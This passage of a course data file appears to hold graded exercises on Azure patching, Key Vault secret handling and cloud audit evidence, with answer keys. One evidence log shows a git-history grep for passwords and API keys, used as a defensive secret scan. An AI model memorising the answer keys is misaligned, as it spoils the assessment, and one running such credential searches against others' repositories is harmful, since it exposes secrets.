          "Lesson 1: for virtual machines you patch the guest operating system and the software on it. For platform services such as Azure SQL Database the provider patches the underlying system, though you may still choose maintenance timing or engine versions.",
      },
      {
        id: "priority",
        kind: "single",
        lesson: 1,
        prompt: "Which server should be patched first, if everything cannot happen at once?",
        options: [
          { id: "a", label: "vm-dev01, because it is the safest to test on." },
          { id: "b", label: "vm-web01 and vm-web02: internet-facing and missing a security update for a known-exploited flaw. They still go through the test ring first, then in turn." },
          { id: "c", label: "sqldb-orders, because databases matter most." },
          { id: "d", label: "Whichever server is alphabetically first." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: priority comes from the severity, whether the machine is exposed to the internet and whether the flaw is known to be exploited. Urgency does not remove the process: lesson 5 still tests first and does not patch both web servers at once.",
      },
      {
        id: "inventorygap",
        kind: "single",
        lesson: 1,
        prompt: "vm-batch01 has never been assessed and has no patch-ring tag. What does that tell you?",
        options: [
          { id: "a", label: "It is fine, because it appears in no report." },
          { id: "b", label: "It is a forgotten machine: tag it, assess it and bring it into a ring, or it will quietly fall out of the reports." },
          { id: "c", label: "It is patched by the provider." },
          { id: "d", label: "It should be deleted without asking its owner." },
        ],
        answer: "b",
        explanation:
          "Lessons 1 and 4: without an inventory, forgotten machines never get updates, and machines that are unassessed or unreachable fall out of compliance reports. Consistent tagging also makes patching manageable.",
      },
      {
        id: "commands",
        kind: "table",
        lesson: 2,
        prompt: "Match each command to what it does.",
        columns: ["Command", "What it does"],
        rows: [
          { id: "c1", label: "az vm assess-patches", cells: [{ id: "c1", column: "What it does" }] },
          { id: "c2", label: "az vm install-patches", cells: [{ id: "c2", column: "What it does" }] },
          { id: "c3", label: "az maintenance configuration create (scope InGuestPatch)", cells: [{ id: "c3", column: "What it does" }] },
          { id: "c4", label: "az snapshot create", cells: [{ id: "c4", column: "What it does" }] },
        ],
        options: [
          { id: "scan", label: "Scans for missing updates without installing them" },
          { id: "install", label: "Installs updates now, with a time limit and a reboot setting" },
          { id: "schedule", label: "Defines a recurring patching schedule and its scope" },
          { id: "recovery", label: "Takes a recovery point of a disk before the change" },
          { id: "delete", label: "Removes the update source from the VM" },
        ],
        answer: { c1: "scan", c2: "install", c3: "schedule", c4: "recovery" },
        explanation:
          "Lessons 2, 3 and 5: assessment checks, installation applies, a maintenance configuration is the schedule, and a snapshot is the recovery point you take before patching.",
      },
      {
        id: "mode",
        kind: "single",
        lesson: 6,
        prompt: "The assessment of vm-web01 says its patch mode is Manual and scheduled runs skip it. What should be changed?",
        options: [
          { id: "a", label: "Set the patch orchestration mode to Azure-orchestrated (AutomaticByPlatform) so Update Manager can act, and turn on periodic assessment." },
          { id: "b", label: "Leave it on Manual and patch by hand when someone remembers." },
          { id: "c", label: "Rename the VM so the schedule picks it up." },
          { id: "d", label: "Open port 3389 to the internet so updates can be pushed." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: for scheduled patching with Update Manager the mode must allow Azure to act. Leaving it on a mode that blocks installation is the reason scheduled runs skip a machine. Periodic assessment then keeps compliance data current about every 24 hours.",
      },
      {
        id: "scope",
        kind: "single",
        lesson: 6,
        prompt: "How should the schedule select the machines in each ring, so new servers are picked up automatically?",
        options: [
          { id: "a", label: "Name each VM in the schedule by hand." },
          { id: "b", label: "Use a dynamic scope that selects by the patch-ring tag." },
          { id: "c", label: "Create one schedule per VM." },
          { id: "d", label: "Select every subscription with no filter, including dev." },
        ],
        answer: "b",
        explanation:
          "Lesson 6: dynamic scopes select machines by subscription, resource group, location or tag when the schedule runs, so a new machine tagged patch-ring=2 joins the right schedule. Selecting by name means new servers are never patched.",
      },
      {
        id: "window",
        kind: "multi",
        lesson: 3,
        prompt: "Which choices make a good production window for the shop? Choose all that apply.",
        options: [
          { id: "slot", label: "Saturday 02:00 to 05:00 UK time, agreed with the shop team, with the time zone stated" },
          { id: "stagger", label: "vm-web01 and vm-web02 in different windows, or patched one at a time, so one always serves" },
          { id: "length", label: "A window long enough for the update and a reboot (about 40 minutes per server) and short enough not to overrun" },
          { id: "same", label: "Every server in the same window, so everything is finished at once" },
          { id: "silent", label: "No notice to the service desk, to avoid worrying anyone" },
        ],
        answer: ["slot", "stagger", "length"],
        explanation:
          "Lesson 3: choose low-traffic hours with the application owner, state the time zone, stagger a pair so the service stays up, and size the window for the update and the reboot. One window for everyone puts every service down at the same moment, and the people who will see the outage should be told.",
      },
      {
        id: "reboot",
        kind: "single",
        lesson: 2,
        prompt: "Which reboot rule fits the shop?",
        options: [
          { id: "a", label: "Reboot setting IfRequired, with the two web servers in separate runs so only one restarts at a time." },
          { id: "b", label: "Never reboot, so there is no downtime." },
          { id: "c", label: "Always reboot every server together at the end of the window." },
          { id: "d", label: "Reboot only when a user complains." },
        ],
        answer: "a",
        explanation:
          "Lessons 2 and 3: reboot when an update needs it and stagger machines so a service with two web servers always has one running. Updates that need a restart do not take effect until it happens.",
      },
      {
        id: "baseline",
        kind: "single",
        lesson: 4,
        prompt: "The security team wants Critical and Security updates approved, but not on the day they are released. What should the baseline include?",
        options: [
          { id: "a", label: "An approval rule for those classifications with an approval delay of several days, such as 7." },
          { id: "b", label: "Instant approval of every update, so no machine falls behind." },
          { id: "c", label: "A permanent rejection of every update that ever caused a problem." },
          { id: "d", label: "The same baseline for dev and production, with no differences." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a delay gives early problems with an update time to appear before it reaches your machines. Approving everything instantly gives no testing time, a permanent rejection is never revisited, and development and production deserve separate baselines.",
      },
      {
        id: "compliance",
        kind: "multi",
        lesson: 4,
        prompt: "What should Nina's compliance report include? Choose all that apply.",
        options: [
          { id: "per", label: "Compliance per environment and owner, not only one overall figure" },
          { id: "exposed", label: "The internet-facing servers called out, so one server far behind is not hidden in the average" },
          { id: "unreach", label: "Machines that are off, unassessed or unreachable, with an owner and a fix date" },
          { id: "avg", label: "Only the overall percentage, to keep it short" },
        ],
        answer: ["per", "exposed", "unreach"],
        explanation:
          "Lessons 4 and 5: report compliance per environment and owner, watch the one exposed server that is far behind, and give machines that cannot patch a ticket, an owner and a date rather than silence. A single overall score hides all of that.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 5,
        prompt: "Put the monthly patching cycle in order for the production web servers.",
        items: [
          { id: "pilot", label: "Patch vm-web01, check its health, then patch vm-web02" },
          { id: "snapshot", label: "Take a recovery point of each machine and write the rollback step into the change ticket" },
          { id: "test", label: "Patch the test ring (patch-ring=1) and check the application, not just the boot" },
          { id: "record", label: "Read the run history, review compliance and record what was installed and when" },
          { id: "assess", label: "Assess every machine for missing updates" },
        ],
        answer: ["assess", "test", "snapshot", "pilot", "record"],
        explanation:
          "Lessons 5 and 6: assess, patch the test ring first, take recovery points before production, roll out in stages and check health between them, then read the history and record the result.",
      },
      {
        id: "rollback",
        kind: "single",
        lesson: 5,
        prompt: "An update breaks the application on vm-app01 (Ubuntu). What is the reliable rollback?",
        options: [
          { id: "a", label: "Uninstall the package updates one by one, because every Linux update can be cleanly reversed." },
          { id: "b", label: "Restore the disk snapshot or redeploy from the recovery point taken before patching." },
          { id: "c", label: "Wait to see whether the problem goes away." },
          { id: "d", label: "Patch it again with the same update." },
        ],
        answer: "b",
        explanation:
          "Lesson 5: Windows updates can often be uninstalled, but many Linux package updates cannot be cleanly reversed, so restoring a snapshot or redeploying is the reliable rollback. That is why the recovery point comes before the window starts.",
      },
      {
        id: "hotpatch",
        kind: "multi",
        lesson: 6,
        prompt: "The team asks whether hotpatching would end reboots. Which statements are true? Choose all that apply.",
        options: [
          { id: "baseline", label: "In baseline months (four a year) a cumulative update is installed and the machine must reboot." },
          { id: "between", label: "In the months between, supported Windows Server machines install security updates without a restart." },
          { id: "prereq", label: "It needs supported machines and prerequisites, and the current Microsoft documentation should be checked." },
          { id: "skip", label: "It removes the need for assessment, a test ring and a rollback plan." },
          { id: "linux", label: "It also applies to Ubuntu servers such as vm-app01." },
        ],
        answer: ["baseline", "between", "prereq"],
        explanation:
          "Lesson 6: hotpatching installs some Windows security updates without a reboot in the months between baseline months, on supported Windows Server only. It is not a way to skip planning, and Linux machines continue to use ordinary package updates.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "key-vault-and-secrets-management",
    slug: "move-secrets-out-of-config-files",
    ticket: {
      id: "CHG-3052",
      title: "Move Secrets out of Config Files",
      priority: "High",
      from: "Nina Haas, Security Analyst",
      request:
        "Connection strings are checked into the repository. Please move them somewhere safe, let the app read them without a password of its own, rotate what has leaked, and make sure we can see who reads them.",
      requirements: [
        "Secrets in a vault",
        "The app reads them with a managed identity",
        "Old secrets rotated",
        "Logging on",
        "Complete all parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Nina's note",
        kind: "email",
        body:
          "Subject: Passwords in Git\n\nHi,\nA code scan found the payroll database connection string and a partner API key in appsettings.json, and both have been in the repository for over a year. The app is app-payroll-prod, an App Service. I would like them in a key vault, read by the app with no password of its own. I would also like to know who reads them from now on.\nThanks, Nina",
      },
      {
        id: "scan",
        title: "Repository scan result",
        kind: "log",
        body:
          "$ git log -p | grep -i -E \"password|secret|apikey|connectionstring\" | head\n\n+  \"ConnectionStrings:Payroll\": \"Server=sql-payroll.example.net;User=payroll_app;Password=<redacted>\"\n+  \"PartnerApiKey\": \"<redacted>\"\n+  \"TlsCertPassword\": \"<redacted>\"\n\nFirst seen: 14 months ago. Visible to 23 people with repository access.",
      },
      {
        id: "plan",
        title: "Proposed vault settings",
        kind: "table",
        body:
          "Setting | Draft value\nName | kv-payroll-prod (one vault for this app and environment)\nPermission model | Not decided\nPurge protection | Not decided\nNetwork access | Currently open to all networks\nApp identity | None yet\nAudit logging | Off",
      },
      {
        id: "audit",
        title: "Current role assignments on the vault",
        kind: "table",
        body:
          "Principal | Role | Scope\nadmin@contoso.example | Key Vault Administrator | kv-payroll-prod\napp-payroll-prod (managed identity) | Contributor | whole subscription\nOld contractor account | Key Vault Secrets User | kv-payroll-prod",
      },
    ],
    parts: [
      {
        id: "types",
        kind: "table",
        lesson: 1,
        prompt: "Sort each item into the Key Vault object type it belongs to.",
        columns: ["Item", "Object type"],
        rows: [
          { id: "t1", label: "The payroll database connection string", cells: [{ id: "t1", column: "Object type" }] },
          { id: "t2", label: "The key that encrypts the payroll data disk", cells: [{ id: "t2", column: "Object type" }] },
          { id: "t3", label: "The TLS certificate for the payroll site, with its renewal", cells: [{ id: "t3", column: "Object type" }] },
        ],
        options: [
          { id: "secret", label: "Secret" },
          { id: "key", label: "Key" },
          { id: "cert", label: "Certificate" },
        ],
        answer: { t1: "secret", t2: "key", t3: "cert" },
        explanation:
          "Lesson 1: a secret is a small private value such as a connection string, a key stays in the vault and performs cryptographic operations for you, and a certificate is an X.509 certificate with a lifecycle that Key Vault can renew.",
      },
      {
        id: "leaked",
        kind: "single",
        lesson: 1,
        prompt: "The connection string has been in Git history for 14 months. What do you do about the old value?",
        options: [
          { id: "a", label: "Delete the line from appsettings.json. Git no longer shows it, so it is safe." },
          { id: "b", label: "Treat it as leaked: move the secret to the vault and rotate it, because the old value is still in history." },
          { id: "c", label: "Leave it alone, because the repository is private." },
          { id: "d", label: "Copy it into the ticket so everyone knows what changed." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: Git history keeps a deleted line forever, so any secret found in code must be treated as leaked and replaced after it is moved. Putting it in a ticket spreads it further.",
      },
      {
        id: "create",
        kind: "single",
        lesson: 2,
        prompt: "Which creation settings fit a production vault for the payroll app?",
        options: [
          { id: "a", label: "--enable-rbac-authorization true and --enable-purge-protection true, with a retention period set." },
          { id: "b", label: "Access policies, no purge protection, so it is easy to delete later." },
          { id: "c", label: "One shared vault for every application in the company." },
          { id: "d", label: "A vault name of 2 characters to keep it short." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: use Azure RBAC for the data plane and turn on purge protection for production. Use one vault per application and environment, and remember vault names are globally unique and 3 to 24 characters.",
      },
      {
        id: "adminaccess",
        kind: "single",
        lesson: 2,
        prompt: "An administrator creates the vault as subscription Owner but the portal says \"You are unauthorized to view these contents\". Why?",
        options: [
          { id: "a", label: "Owner is a management-plane role. Reading secrets needs a data-plane role such as Key Vault Administrator." },
          { id: "b", label: "Key Vault is broken and should be recreated." },
          { id: "c", label: "Secrets can only be read from the command line." },
          { id: "d", label: "Owner needs a second subscription." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: creating a vault does not give you permission to read its secrets, and management roles such as Owner do not allow data access. Assign a data role at the vault scope.",
      },
      {
        id: "network",
        kind: "single",
        lesson: 2,
        prompt: "The vault is open to all networks. What is the right fix?",
        options: [
          { id: "a", label: "Leave it open, because authentication is enough." },
          { id: "b", label: "Set the default action to Deny and allow only trusted addresses or subnets, or disable public access and use a private endpoint." },
          { id: "c", label: "Delete the firewall rules to make it simpler." },
          { id: "d", label: "Email the vault URL to the admins as protection." },
        ],
        answer: "b",
        explanation:
          "Lesson 2: restrict network access with the vault firewall, or disable public access and use a private endpoint, so the vault cannot be reached from anywhere.",
      },
      {
        id: "identity",
        kind: "single",
        lesson: 3,
        prompt: "How should app-payroll-prod authenticate to the vault?",
        options: [
          { id: "a", label: "Store a client secret for the vault in appsettings.json." },
          { id: "b", label: "Use a managed identity, so there is no credential to store." },
          { id: "c", label: "Give the app Priya's password." },
          { id: "d", label: "Make the vault public so the app needs no sign-in." },
        ],
        answer: "b",
        explanation:
          "Lesson 3: if the app needs a password to open the vault you have only moved the problem. A managed identity is used automatically and carries no credential.",
      },
      {
        id: "role",
        kind: "table",
        lesson: 3,
        prompt: "Choose the right role for each principal on kv-payroll-prod.",
        columns: ["Principal", "Role"],
        rows: [
          { id: "r1", label: "app-payroll-prod managed identity (reads secret values)", cells: [{ id: "r1", column: "Role" }] },
          { id: "r2", label: "A service that signs data using a key in the vault", cells: [{ id: "r2", column: "Role" }] },
          { id: "r3", label: "A person who manages certificates", cells: [{ id: "r3", column: "Role" }] },
        ],
        options: [
          { id: "secretsuser", label: "Key Vault Secrets User" },
          { id: "cryptouser", label: "Key Vault Crypto User" },
          { id: "certofficer", label: "Key Vault Certificates Officer" },
          { id: "contributor", label: "Contributor on the subscription" },
        ],
        answer: { r1: "secretsuser", r2: "cryptouser", r3: "certofficer" },
        explanation:
          "Lesson 3: Secrets User reads secret values, Crypto User performs key operations and Certificates Officer manages certificates. Assign the smallest role at the smallest scope that works.",
      },
      {
        id: "fixrole",
        kind: "multi",
        lesson: 3,
        prompt: "Look at the current role assignments. Which changes should be made? Choose all that apply.",
        options: [
          { id: "narrow", label: "Replace the app identity's Contributor on the whole subscription with Key Vault Secrets User on the vault." },
          { id: "contractor", label: "Remove the old contractor account's access." },
          { id: "admin", label: "Review that admin@contoso.example still needs Key Vault Administrator." },
          { id: "owner", label: "Give the app identity Key Vault Administrator, so it can never be refused." },
          { id: "all", label: "Add the whole company as Key Vault Secrets User." },
        ],
        answer: ["narrow", "contractor", "admin"],
        explanation:
          "Lessons 3 and 5: least privilege means the narrowest role at the narrowest scope, and role assignments are reviewed and removed when a person or project has gone. Broader roles only add risk.",
      },
      {
        id: "reference",
        kind: "single",
        lesson: 3,
        prompt: "How do you let the App Service read the secret into its DB_PASSWORD setting with no code change?",
        options: [
          { id: "a", label: "Set the app setting to @Microsoft.KeyVault(SecretUri=...), resolved with the app's managed identity." },
          { id: "b", label: "Paste the secret value into the app setting, because app settings are hidden." },
          { id: "c", label: "Commit the value to a different branch." },
          { id: "d", label: "Type the secret with --value on the command line." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a Key Vault reference lets the platform fetch the value. Typing the secret with --value saves it in shell history, so read it from a file or a prompt.",
      },
      {
        id: "refcheck",
        kind: "single",
        lesson: 3,
        prompt: "You assigned the role and the reference shows an error a minute later. What is the sensible next step?",
        options: [
          { id: "a", label: "Wait a few minutes for the role assignment to apply, then check again for a green tick before changing anything." },
          { id: "b", label: "Delete the vault and start again." },
          { id: "c", label: "Give the app Owner on the subscription." },
          { id: "d", label: "Turn off all logging." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: role assignments take a few minutes to apply, and the portal shows a green tick for a working reference. Check before assuming the setup is broken.",
      },
      {
        id: "rotation",
        kind: "order",
        lesson: 4,
        prompt: "Put the safe rotation of the partner API key in order.",
        items: [
          { id: "remove", label: "Revoke the old key at the partner" },
          { id: "switch", label: "Move the app over to the new version and check it works" },
          { id: "add", label: "Get a new key from the partner, which accepts both for now" },
          { id: "store", label: "Set the new value as a new version of the secret in the vault, with an expiry date" },
        ],
        answer: ["add", "store", "switch", "remove"],
        explanation:
          "Lesson 4: safe rotation keeps two valid credentials during the change: add the new one, move the apps over, then remove the old one. Replacing the old one first is how outages happen.",
      },
      {
        id: "expiry",
        kind: "single",
        lesson: 4,
        prompt: "What is the point of setting an expiry date on each secret?",
        options: [
          { id: "a", label: "It makes the date visible so you can alert before it lapses. It does not rotate anything by itself." },
          { id: "b", label: "It automatically creates and distributes the new secret." },
          { id: "c", label: "It deletes the secret and its history permanently on that day." },
          { id: "d", label: "It encrypts the secret again." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: an expiry date makes the lifetime visible and lets you alert on it. Pair it with an Event Grid event such as SecretNearExpiry, otherwise the secret lapses in production unnoticed.",
      },
      {
        id: "awsrotate",
        kind: "table",
        lesson: 4,
        prompt: "The shop also keeps one database in AWS. Match each need to the AWS service.",
        columns: ["Need", "Service"],
        rows: [
          { id: "a1", label: "Store a database password and rotate it every 30 days", cells: [{ id: "a1", column: "Service" }] },
          { id: "a2", label: "Manage the encryption key and rotate it each year", cells: [{ id: "a2", column: "Service" }] },
          { id: "a3", label: "Record who called GetSecretValue", cells: [{ id: "a3", column: "Service" }] },
        ],
        options: [
          { id: "sm", label: "AWS Secrets Manager" },
          { id: "kms", label: "AWS KMS" },
          { id: "ct", label: "AWS CloudTrail" },
          { id: "acm", label: "AWS Certificate Manager" },
        ],
        answer: { a1: "sm", a2: "kms", a3: "ct" },
        explanation:
          "Lessons 1, 4 and 5: Secrets Manager stores and rotates secrets, KMS manages encryption keys and their rotation, and CloudTrail records every Secrets Manager and KMS API call.",
      },
      {
        id: "logging",
        kind: "single",
        lesson: 5,
        prompt: "Nina asks for a record of who reads the secrets. What do you set up?",
        options: [
          { id: "a", label: "Nothing: Key Vault logs every read by default." },
          { id: "b", label: "A diagnostic setting that sends the AuditEvent category to a Log Analytics workspace." },
          { id: "c", label: "A diagnostic setting for the Metrics category only." },
          { id: "d", label: "A note in the ticket that reads are normal." },
        ],
        answer: "b",
        explanation:
          "Lesson 5: Key Vault does not keep a log of reads unless you ask. A diagnostic setting for AuditEvent records the operation, the caller, the source address and the result.",
      },
      {
        id: "query",
        kind: "multi",
        lesson: 5,
        prompt: "Which things are worth an alert or a regular review once the logs flow? Choose all that apply.",
        options: [
          { id: "burst", label: "A burst of SecretGet calls" },
          { id: "ip", label: "Access from an address nobody expects" },
          { id: "forbidden", label: "Repeated Forbidden results" },
          { id: "reviews", label: "A scheduled review of who holds roles on the vault" },
          { id: "none", label: "Nothing, because collecting the logs is enough" },
        ],
        answer: ["burst", "ip", "forbidden", "reviews"],
        explanation:
          "Lesson 5: alert on unusual behaviour and review access on a schedule. Collecting logs without an alert or a review is a common mistake.",
      },
      {
        id: "logdest",
        kind: "single",
        lesson: 5,
        prompt: "Where should the audit logs go?",
        options: [
          { id: "a", label: "A Log Analytics workspace outside the vault's own resource group, with a retention period." },
          { id: "b", label: "Into the same vault, as a secret." },
          { id: "c", label: "Nowhere, because the activity log has everything." },
          { id: "d", label: "A shared folder anyone can edit." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: do not send logs to a place an attacker could also tamper with, and give them a retention period. The activity log records management actions such as role assignments, not secret reads.",
      },
      {
        id: "overall",
        kind: "order",
        lesson: 3,
        prompt: "Put the whole change in a safe order.",
        items: [
          { id: "audit", label: "Turn on AuditEvent logging and an alert" },
          { id: "rotate", label: "Rotate the leaked secrets and retire the old values" },
          { id: "vault", label: "Create the vault with RBAC, purge protection and a closed firewall" },
          { id: "ref", label: "Give the app a managed identity and the Secrets User role, then point its settings at the secrets" },
          { id: "store", label: "Store each secret in the vault" },
        ],
        answer: ["vault", "store", "ref", "rotate", "audit"],
        explanation:
          "Lessons 2 to 5: build the protected vault, store the secrets, give the app its access, rotate the old values once the app uses the new ones, and make sure the reads are logged and alerted.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-compliance-and-auditing",
    slug: "prepare-evidence-for-the-audit",
    ticket: {
      id: "REQ-3054",
      title: "Prepare Evidence for the Audit",
      priority: "Normal",
      from: "Priya Nair, Compliance Lead",
      request:
        "The auditors arrive in two weeks. Which cloud records prove that we control access and keep logs? Please work out what to collect, where it comes from and how long it must be kept.",
      requirements: [
        "Access control evidence",
        "Logging evidence",
        "Provider certifications",
        "A tidy evidence pack",
        "Complete all parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Priya's email",
        kind: "email",
        body:
          "Subject: Audit in two weeks\n\nHi,\nOur retail customers in Germany and France are asking for our ISO 27001 status, and the external auditors want evidence for the year 1 January to 31 December. I have the auditor's request list below. I do not know what the cloud can give me. Someone said the provider's SOC 2 report covers us, and someone else said the Azure activity log has everything. Can you check both claims?\nThanks, Priya",
      },
      {
        id: "requests",
        title: "Auditor's request list",
        kind: "table",
        body:
          "Ref | Control | Evidence requested\nAC-01 | Access to production is limited and reviewed | List of role assignments; proof of a recent access review\nAC-02 | Administrators use multifactor authentication | Proof that MFA is required for administrators\nLG-01 | Administrative actions are logged | Log configuration and sample entries for the year\nLG-02 | Logs cannot be altered | Retention and immutability settings\nPR-01 | The hosting provider is independently audited | Provider certificate and audit report\nDR-01 | Personal data of EU customers stays in the EU | Location restriction and where data lives",
      },
      {
        id: "setup",
        title: "What exists today",
        kind: "table",
        body:
          "Item | State\nAzure subscription activity log | On by default, never exported\nStorage account and Key Vault resource logs | No diagnostic settings\nEntra sign-in and audit logs | Kept only for the tenant default\nLog Analytics workspace law-audit | Retention 30 days\nAudit log container in stauditlogs | No immutability policy\nAWS account (small data tool) | CloudTrail event history only\nAzure Policy | No location restriction\nAccess review | Last done 14 months ago",
      },
      {
        id: "retention",
        title: "Retention decision from the compliance lead",
        kind: "note",
        body:
          "Audit logs: keep 365 days for the audit, then delete. Customer order records contain personal data: delete when no longer needed, never keep forever. If a legal case is opened, the affected data is held until it closes.",
      },
    ],
    parts: [
      {
        id: "framework",
        kind: "table",
        lesson: 1,
        prompt: "Match each item to the correct description.",
        columns: ["Item", "What it is"],
        rows: [
          { id: "f1", label: "GDPR", cells: [{ id: "f1", column: "What it is" }] },
          { id: "f2", label: "ISO/IEC 27001", cells: [{ id: "f2", column: "What it is" }] },
          { id: "f3", label: "SOC 2 Type II", cells: [{ id: "f3", column: "What it is" }] },
          { id: "f4", label: "PCI DSS", cells: [{ id: "f4", column: "What it is" }] },
        ],
        options: [
          { id: "law", label: "EU law protecting personal data" },
          { id: "cert", label: "A certifiable standard for managing information security" },
          { id: "report", label: "An audit report that tests controls over a period" },
          { id: "card", label: "Requirements for card payment data" },
          { id: "us", label: "US health information law" },
        ],
        answer: { f1: "law", f2: "cert", f3: "report", f4: "card" },
        explanation:
          "Lesson 1: GDPR is law, ISO 27001 is a certifiable standard, a SOC 2 Type II report tests that controls worked over a period (Type I looks only at design at one date) and PCI DSS applies to card data.",
      },
      {
        id: "gdpr",
        kind: "single",
        lesson: 1,
        prompt: "The company is in the UK. Does GDPR matter for the German and French customers' data?",
        options: [
          { id: "a", label: "Yes: it applies to any organisation handling the personal data of people in the EU, wherever the organisation is." },
          { id: "b", label: "No: only companies based in the EU need to follow it." },
          { id: "c", label: "No: using a certified cloud makes it unnecessary." },
          { id: "d", label: "Only if the company takes card payments." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: treating GDPR as only a European company's problem is a common mistake. It follows the data subjects, and a certified cloud does not make you compliant.",
      },
      {
        id: "residency",
        kind: "single",
        lesson: 1,
        prompt: "How do you turn DR-01 (EU personal data stays in the EU) into something the cloud enforces?",
        options: [
          { id: "a", label: "Assign an allowed-locations Azure Policy listing only EU Regions such as northeurope and westeurope." },
          { id: "b", label: "Ask staff to remember it." },
          { id: "c", label: "Pick the cheapest Region and note it in a wiki." },
          { id: "d", label: "Disable all logging so no data is stored." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: turn each rule into a constraint you can enforce. Choosing a Region is a compliance decision as well as a performance one, so an allowed-locations policy makes the rule automatic.",
      },
      {
        id: "claim1",
        kind: "single",
        lesson: 2,
        prompt: "Someone said the provider's SOC 2 report covers the company. What is true?",
        options: [
          { id: "a", label: "It proves how the provider runs its facilities and platform, but says nothing about how we configured our own resources." },
          { id: "b", label: "It makes our configuration compliant automatically." },
          { id: "c", label: "It replaces our own access and log evidence for every control." },
          { id: "d", label: "It has no use as evidence at all." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: under shared responsibility the provider's reports cover the provider's part. Giving an auditor the provider's report as proof of your own configuration is a common mistake, though it does answer PR-01.",
      },
      {
        id: "reportcheck",
        kind: "multi",
        lesson: 2,
        prompt: "Before attaching the provider's ISO 27001 certificate and SOC 2 Type II report for PR-01, what should you check? Choose all that apply.",
        options: [
          { id: "scope", label: "That the services and Regions the company uses are in the report's scope" },
          { id: "period", label: "That the report period is recent" },
          { id: "cuec", label: "The complementary user entity controls, which are the customer's own part of the job" },
          { id: "terms", label: "That sharing it respects the confidentiality terms accepted on download" },
          { id: "none", label: "Nothing: any report will do" },
        ],
        answer: ["scope", "period", "cuec", "terms"],
        explanation:
          "Lesson 2: a report has a scope and a period, lists responsibilities the provider expects of you, and some come with a confidentiality agreement.",
      },
      {
        id: "portals",
        kind: "table",
        lesson: 2,
        prompt: "Where do you find each item?",
        columns: ["Item", "Where"],
        rows: [
          { id: "p1", label: "Microsoft's audit reports and certificates", cells: [{ id: "p1", column: "Where" }] },
          { id: "p2", label: "AWS's compliance reports", cells: [{ id: "p2", column: "Where" }] },
          { id: "p3", label: "A score and improvement actions for our own Microsoft cloud setup", cells: [{ id: "p3", column: "Where" }] },
        ],
        options: [
          { id: "stp", label: "Service Trust Portal" },
          { id: "artifact", label: "AWS Artifact" },
          { id: "cm", label: "Microsoft Purview Compliance Manager" },
          { id: "cloudtrail", label: "CloudTrail" },
        ],
        answer: { p1: "stp", p2: "artifact", p3: "cm" },
        explanation:
          "Lesson 2: Microsoft publishes its reports in the Service Trust Portal, AWS in AWS Artifact, and Compliance Manager assesses your own setup, giving a score that is a guide and not a certification.",
      },
      {
        id: "logs",
        kind: "table",
        lesson: 3,
        prompt: "Which log answers each question?",
        columns: ["Question", "Log"],
        rows: [
          { id: "l1", label: "Who deleted a virtual machine in the subscription?", cells: [{ id: "l1", column: "Log" }] },
          { id: "l2", label: "Who read from the storage account or Key Vault?", cells: [{ id: "l2", column: "Log" }] },
          { id: "l3", label: "Who signed in, and who changed a group or role?", cells: [{ id: "l3", column: "Log" }] },
          { id: "l4", label: "Who called an API in the AWS account?", cells: [{ id: "l4", column: "Log" }] },
        ],
        options: [
          { id: "activity", label: "Azure activity log" },
          { id: "resource", label: "Resource logs from a diagnostic setting" },
          { id: "entra", label: "Microsoft Entra sign-in and audit logs" },
          { id: "trail", label: "AWS CloudTrail" },
        ],
        answer: { l1: "activity", l2: "resource", l3: "entra", l4: "trail" },
        explanation:
          "Lesson 3: the activity log records control-plane actions, resource logs record what happens inside a resource, Entra keeps sign-in and directory audit logs, and CloudTrail records AWS API calls.",
      },
      {
        id: "claim2",
        kind: "single",
        lesson: 3,
        prompt: "Someone said the activity log has everything. The audit covers all of last year. What is the problem?",
        options: [
          { id: "a", label: "The activity log is kept for 90 days only, and it does not hold resource logs, so export it and enable diagnostic settings." },
          { id: "b", label: "There is no problem: it is kept forever." },
          { id: "c", label: "It records only AWS activity." },
          { id: "d", label: "It records every read of every secret by default." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: relying on the 90-day activity log for a year-long audit and assuming resource logs are on by default are two common mistakes. Logging must be on before the audit, not after.",
      },
      {
        id: "logfix",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes close the logging gaps in the current setup? Choose all that apply.",
        options: [
          { id: "export", label: "Send the subscription activity log to the Log Analytics workspace" },
          { id: "diag", label: "Create diagnostic settings on the storage account and Key Vault" },
          { id: "entra", label: "Export Entra sign-in and audit logs to the workspace, because retention in Entra itself is short" },
          { id: "trail", label: "Create a multi-Region CloudTrail trail with log file validation" },
          { id: "relax", label: "Let administrators edit the log container so mistakes can be fixed" },
        ],
        answer: ["export", "diag", "entra", "trail"],
        explanation:
          "Lesson 3: send logs to a central place, collect resource logs with diagnostic settings, export Entra logs, and use a multi-Region trail with validation so you can show the files were not altered. Administrators must not be able to edit logs about their own actions.",
      },
      {
        id: "evidence",
        kind: "table",
        lesson: 4,
        prompt: "Choose the evidence that answers each request.",
        columns: ["Request", "Evidence"],
        rows: [
          { id: "e1", label: "AC-01: list of role assignments", cells: [{ id: "e1", column: "Evidence" }] },
          { id: "e2", label: "LG-01: log configuration", cells: [{ id: "e2", column: "Evidence" }] },
          { id: "e3", label: "AC-01 (AWS): who has credentials and how old they are", cells: [{ id: "e3", column: "Evidence" }] },
          { id: "e4", label: "LG-01 (AWS): proof the trail is logging", cells: [{ id: "e4", column: "Evidence" }] },
        ],
        options: [
          { id: "ra", label: "az role assignment list --all --include-inherited, exported" },
          { id: "ds", label: "az monitor diagnostic-settings subscription list, exported as JSON" },
          { id: "cr", label: "aws iam get-credential-report, saved as CSV" },
          { id: "ts", label: "aws cloudtrail get-trail-status, saved" },
          { id: "shot", label: "A cropped screenshot with no date or account" },
        ],
